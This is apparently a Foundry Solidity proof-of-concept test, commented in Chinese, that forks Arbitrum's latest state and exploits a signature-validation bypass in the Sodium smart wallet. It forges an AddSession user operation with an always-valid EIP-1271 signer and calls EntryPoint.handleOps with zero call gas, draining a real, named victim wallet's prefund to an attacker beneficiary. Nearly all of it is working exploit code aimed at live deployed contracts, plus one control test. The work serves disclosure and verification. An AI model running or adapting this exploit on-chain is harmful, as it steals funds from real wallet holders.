// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.12;

import {IEntryPoint} from "contracts/eip4337/interfaces/IEntryPoint.sol";
import {UserOperation} from "contracts/eip4337/interfaces/UserOperation.sol";
import {Sodium, Transaction} from "contracts/Sodium.sol";
import {SecurityManager} from "contracts/base/SecurityManager.sol";

import {AlwaysValid1271, Rejecting1271} from "../src/PoCHelpers.sol";

interface Vm {
    struct Log {
        bytes32[] topics;
        bytes data;
        address emitter;
    }

    function createSelectFork(string calldata urlOrAlias)
        external
        returns (uint256);

    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber)
        external
        returns (uint256);

    function envString(string calldata name) external view returns (string memory);

    function envOr(string calldata name, uint256 defaultValue)
        external
        view
        returns (uint256);

    function load(address target, bytes32 slot) external view returns (bytes32);

    function deal(address account, uint256 newBalance) external;

    function prank(address sender) external;

    function recordLogs() external;

    function getRecordedLogs() external returns (Log[] memory);
}

/// Fork Arbitrum 最新区块状态，验证 Sodium 签名校验绕过漏洞至今仍可利用。
///
/// 说明：
/// - Step 1：伪造 EIP-1271 signer + sessionKey==signer → validateUserOp 返回 0
/// - Step 2/3：走真实攻击路径 EntryPoint.handleOps + callGasLimit=0，结算 gas 给 beneficiary
/// - Step 2 旁证：空/垃圾 authProof 在真实 SodiumAuth 上会 revert（永久会话接管这条窄路径不可用，
///   但不等于漏洞已修复——验证阶段从未查 authProof，押金在执行失败前已结算）
/// - Step 4：Rejecting1271 对照组，证明并非“随便传什么都行”
contract SodiumLatestSnapshotTakeoverTest {
    Vm internal constant VM =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address internal constant ENTRYPOINT =
        0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789;
    address internal constant SODIUM_IMPL =
        0xb5BC46dF04dEe31D219E7664122e29EEd9506b8b;
    // 未被 7/12 攻击命中、仍绑定漏洞 Singleton 的真实存量钱包
    address internal constant VICTIM =
        0x5929BbfE76d4cf28A99D414b5d69B064902Eda61;
    address internal constant SODIUM_AUTH =
        0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6;

    address internal constant BENEFICIARY = address(0xBEEF);

    // 低、可控的本地 gas 价，避免一次抽干 fork 余额；足以证明结算路径。
    uint256 internal constant GAS_PRICE = 1 gwei;
    uint256 internal constant VERIFICATION_GAS_LIMIT = 300_000;
    uint256 internal constant PRE_VERIFICATION_GAS = 100_000;

    bytes32 internal constant USER_OP_EVENT_TOPIC =
        keccak256(
            "UserOperationEvent(bytes32,address,address,uint256,bool,uint256,uint256)"
        );

    event ForkSnapshot(
        uint256 forkBlock,
        address victim,
        address sodiumImpl,
        address evilSigner
    );
    event PoCStep(string step, string detail);
    event SettlementResult(uint256 actualGasCost, uint256 beneficiaryGain);

    IEntryPoint internal entryPoint;
    address internal victim;
    AlwaysValid1271 internal evilSigner;
    uint256 internal forkBlock;

    function setUp() public {
        // FORK_BLOCK：由外部传入“运行时最新区块”；未设置时退回 createSelectFork(url) 的 latest。
        // 推荐：export FORK_BLOCK=$(cast block-number --rpc-url "$FORK_URL")
        uint256 requested = VM.envOr("FORK_BLOCK", uint256(0));
        if (requested == 0) {
            VM.createSelectFork(VM.envString("FORK_URL"));
        } else {
            VM.createSelectFork(VM.envString("FORK_URL"), requested);
        }
        forkBlock = block.number;

        entryPoint = IEntryPoint(ENTRYPOINT);
        victim = VICTIM;
        evilSigner = new AlwaysValid1271();

        require(ENTRYPOINT.code.length > 0, "entrypoint missing on fork");
        require(SODIUM_IMPL.code.length > 0, "sodium impl missing on fork");
        require(SODIUM_AUTH.code.length > 0, "sodium auth missing on fork");
        require(victim.code.length > 0, "victim proxy missing on fork");

        // Sodium 自定义 slot：SLOAD(address(this)) == implementation
        bytes32 implSlot = VM.load(
            victim,
            bytes32(uint256(uint160(victim)))
        );
        require(
            address(uint160(uint256(implSlot))) == SODIUM_IMPL,
            "victim not bound to vulnerable singleton"
        );

        require(
            address(Sodium(payable(victim)).entryPoint()) == ENTRYPOINT,
            "victim not bound to fork EntryPoint"
        );

        // 必须晚于攻击区块，证明这是攻击后的最新/近期 snapshot
        require(forkBlock > 483046805, "fork should be after attack block");
        if (requested != 0) {
            require(forkBlock == requested, "fork block mismatch");
        }

        emit ForkSnapshot(forkBlock, victim, SODIUM_IMPL, address(evilSigner));
    }

    /// Step 1：验证阶段——伪造 AddSession UserOp，真实钱包判定签名有效。
    function test_PoC_LatestSnapshot_ValidateUserOp_AcceptsForgedAddSession()
        public
    {
        UserOperation memory op = _forgedAddSessionUserOp(
            address(evilSigner),
            hex"00"
        );

        VM.prank(ENTRYPOINT);
        // missingAccountFunds=0：本步只关心签名判定，不触发补押。
        uint256 validationData = Sodium(payable(victim)).validateUserOp(
            op,
            bytes32(0),
            0
        );

        require(
            validationData == 0,
            "expected validationData == 0 (forged AddSession judged valid)"
        );
        emit PoCStep(
            "step1",
            "PASS: validateUserOp accepted forged AddSession on latest snapshot"
        );
    }

    /// Step 2/3：完整攻击路径——handleOps + callGasLimit=0，beneficiary 收到结算，
    /// 业务执行失败，恶意 session 不会被写入（执行阶段 OOG / Auth revert 前已结算）。
    function test_PoC_LatestSnapshot_PrefundDrainViaHandleOps() public {
        uint256 victimEthBefore = victim.balance;
        uint256 victimDepositBefore = entryPoint.balanceOf(victim);
        uint256 beneficiaryBefore = BENEFICIARY.balance;
        uint256 nonceBefore = entryPoint.getNonce(victim, 0);

        // 演示性补足：原余额可能不足以覆盖本地 cold-fork 的 verificationGas；
        // 与 SodiumPrefundDrain 定量测试同样做法，不影响“漏洞是否存在”结论。
        uint256 requiredPrefund = (VERIFICATION_GAS_LIMIT +
            PRE_VERIFICATION_GAS) * GAS_PRICE;
        if (victimEthBefore + victimDepositBefore < requiredPrefund) {
            VM.deal(victim, requiredPrefund + 0.1 ether);
            emit PoCStep(
                "note",
                "vm.deal used to top up victim for demo-scale settlement"
            );
        }

        uint256 victimTotalBefore = victim.balance +
            entryPoint.balanceOf(victim);

        UserOperation memory op = _forgedAddSessionUserOp(
            address(evilSigner),
            hex"00"
        );
        // 攻击语义：callGasLimit=0，执行必然失败，但不影响已结算押金。
        op.callGasLimit = 0;
        op.verificationGasLimit = VERIFICATION_GAS_LIMIT;
        op.preVerificationGas = PRE_VERIFICATION_GAS;
        op.maxFeePerGas = GAS_PRICE;
        op.maxPriorityFeePerGas = GAS_PRICE;
        op.nonce = entryPoint.getNonce(victim, 0);

        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        VM.recordLogs();
        entryPoint.handleOps(ops, payable(BENEFICIARY));

        uint256 victimTotalAfter = victim.balance +
            entryPoint.balanceOf(victim);
        uint256 beneficiaryAfter = BENEFICIARY.balance;
        uint256 nonceAfter = entryPoint.getNonce(victim, 0);
        (bool success, uint256 actualGasCost, ) = _userOpResultFromLogs();

        // 1) 验签通过：nonce 前进
        require(nonceAfter == nonceBefore + 1, "nonce did not advance");

        // 2) 执行失败（callGasLimit=0 / Auth 侧不会真正写 session）
        require(!success, "expected UserOperationEvent.success == false");

        // 3) beneficiary 收到 gas 结算
        require(
            beneficiaryAfter > beneficiaryBefore,
            "beneficiary did not receive gas settlement"
        );
        require(
            beneficiaryAfter - beneficiaryBefore == actualGasCost,
            "beneficiary settlement differs from event"
        );

        // 4) victim 总资产减少 = actualGasCost
        require(
            victimTotalBefore > victimTotalAfter,
            "victim did not pay prefund"
        );
        require(
            victimTotalBefore - victimTotalAfter == actualGasCost,
            "victim loss differs from settlement"
        );

        // 5) 零 call gas：恶意 session 不应被写入
        (bool sessionExists, ) = Sodium(payable(victim)).isSessionOwner(
            address(evilSigner)
        );
        require(
            !sessionExists,
            "session was unexpectedly added despite failed execution"
        );

        // 6) 使用的是 fork 上真实地址
        require(address(entryPoint) == ENTRYPOINT, "not fork EntryPoint");
        require(victim == VICTIM, "not fork victim proxy");
        require(forkBlock > 483046805, "fork should be after attack block");

        emit SettlementResult(
            actualGasCost,
            beneficiaryAfter - beneficiaryBefore
        );
        emit PoCStep(
            "step2_3",
            "PASS: latest-snapshot handleOps drained victim prefund to beneficiary"
        );
    }

    /// Step 2 旁证：直接调用 executeWithSodiumAuthSession(空 proof) 会在真实 SodiumAuth
    /// 上 revert——永久会话接管窄路径不可用；与 Step1/handleOps 路径正交，不代表已修复。
    function test_PoC_LatestSnapshot_GarbageProof_SessionAddRevertsAtAuth()
        public
    {
        SecurityManager.AddSession memory addSession = SecurityManager
            .AddSession({
            sessionKey: address(evilSigner),
            sessionUniqueId: 0x11223344,
            sessionExpires: uint64(block.timestamp + 1 days)
        });
        Transaction[] memory noTxs = new Transaction[](0);

        (bool existingBefore, ) = Sodium(payable(victim)).isSessionOwner(
            address(evilSigner)
        );
        require(!existingBefore, "attacker must not be session owner yet");

        VM.prank(ENTRYPOINT);
        try
            Sodium(payable(victim)).executeWithSodiumAuthSession(
                addSession,
                hex"",
                noTxs
            )
        {
            revert("expected executeWithSodiumAuthSession to revert at SodiumAuth");
        } catch {
            // 预期：真实 SodiumAuth.verifyProof 对空/垃圾 proof revert
        }

        (bool existingAfter, ) = Sodium(payable(victim)).isSessionOwner(
            address(evilSigner)
        );
        require(
            !existingAfter,
            "session must not be registered after reverted auth proof"
        );

        emit PoCStep(
            "step2_side",
            "PASS: garbage authProof reverts at on-chain SodiumAuth (session not granted)"
        );
    }

    /// Step 3 补充：若仅关心“拿到 session 后能否转账”——在 fork overlay 上无法用空 proof
    /// 注册 session，故本测试不伪造链上 Auth；资金影响已由 handleOps 结算测试覆盖。
    /// 这里用 Rejecting1271 对照组覆盖 Step 4。
    function test_Control_Rejecting1271_ValidateUserOpFails() public {
        Rejecting1271 rejecting = new Rejecting1271();
        UserOperation memory op = _forgedAddSessionUserOp(
            address(rejecting),
            hex"00"
        );

        VM.prank(ENTRYPOINT);
        uint256 validationData = Sodium(payable(victim)).validateUserOp(
            op,
            bytes32(0),
            0
        );

        require(
            validationData == 1,
            "Rejecting1271 should make validationData == 1"
        );

        // handleOps 路径也应因 AA24 失败
        op.callGasLimit = 0;
        op.verificationGasLimit = VERIFICATION_GAS_LIMIT;
        op.preVerificationGas = PRE_VERIFICATION_GAS;
        op.maxFeePerGas = GAS_PRICE;
        op.maxPriorityFeePerGas = GAS_PRICE;
        op.nonce = entryPoint.getNonce(victim, 0);

        uint256 beneficiaryBefore = BENEFICIARY.balance;
        uint256 nonceBefore = entryPoint.getNonce(victim, 0);

        UserOperation[] memory ops = new UserOperation[](1);
        ops[0] = op;

        // 可能因余额不足 AA21，先补足以免干扰 AA24 判定
        uint256 requiredPrefund = (VERIFICATION_GAS_LIMIT +
            PRE_VERIFICATION_GAS) * GAS_PRICE;
        VM.deal(victim, requiredPrefund + 0.1 ether);

        try entryPoint.handleOps(ops, payable(BENEFICIARY)) {
            revert("expected handleOps to revert with AA24");
        } catch (bytes memory reason) {
            require(_bytesContainsAa24(reason), "expected AA24 signature error");
        }

        require(
            BENEFICIARY.balance == beneficiaryBefore,
            "beneficiary should be unchanged"
        );
        require(
            entryPoint.getNonce(victim, 0) == nonceBefore,
            "nonce should be unchanged"
        );

        emit PoCStep(
            "step4",
            "PASS: Rejecting1271 blocked validation and handleOps (AA24)"
        );
    }

    // ---------------------------------------------------------------------
    // helpers
    // ---------------------------------------------------------------------

    function _forgedAddSessionUserOp(
        address signer,
        bytes memory authProof
    ) internal view returns (UserOperation memory op) {
        SecurityManager.AddSession memory addSession = SecurityManager
            .AddSession({
            sessionKey: signer,
            sessionUniqueId: 0x11223344,
            sessionExpires: uint64(block.timestamp + 1 days)
        });
        Transaction[] memory transactions = new Transaction[](0);

        bytes memory callData = abi.encodeWithSelector(
            Sodium.executeWithSodiumAuthSession.selector,
            addSession,
            authProof,
            transactions
        );

        op = UserOperation({
            sender: victim,
            nonce: entryPoint.getNonce(victim, 0),
            initCode: hex"",
            callData: callData,
            callGasLimit: 500_000,
            verificationGasLimit: VERIFICATION_GAS_LIMIT,
            preVerificationGas: PRE_VERIFICATION_GAS,
            maxFeePerGas: GAS_PRICE,
            maxPriorityFeePerGas: GAS_PRICE,
            paymasterAndData: hex"",
            signature: abi.encodePacked(bytes1(0x01), signer, bytes1(0x00))
        });
    }

    function _userOpResultFromLogs()
        internal
        returns (
            bool success,
            uint256 actualGasCost,
            uint256 actualGasUsed
        )
    {
        Vm.Log[] memory logs = VM.getRecordedLogs();
        bool found;

        for (uint256 i = 0; i < logs.length; i++) {
            if (
                logs[i].emitter == ENTRYPOINT &&
                logs[i].topics.length == 4 &&
                logs[i].topics[0] == USER_OP_EVENT_TOPIC &&
                address(uint160(uint256(logs[i].topics[2]))) == victim
            ) {
                (, success, actualGasCost, actualGasUsed) = abi.decode(
                    logs[i].data,
                    (uint256, bool, uint256, uint256)
                );
                found = true;
            }
        }

        require(found, "UserOperationEvent not found");
    }

    function _bytesContainsAa24(bytes memory data)
        internal
        pure
        returns (bool)
    {
        if (data.length < 4) return false;
        for (uint256 i = 0; i + 3 < data.length; i++) {
            if (
                data[i] == "A" &&
                data[i + 1] == "A" &&
                data[i + 2] == "2" &&
                data[i + 3] == "4"
            ) {
                return true;
            }
        }
        return false;
    }
}
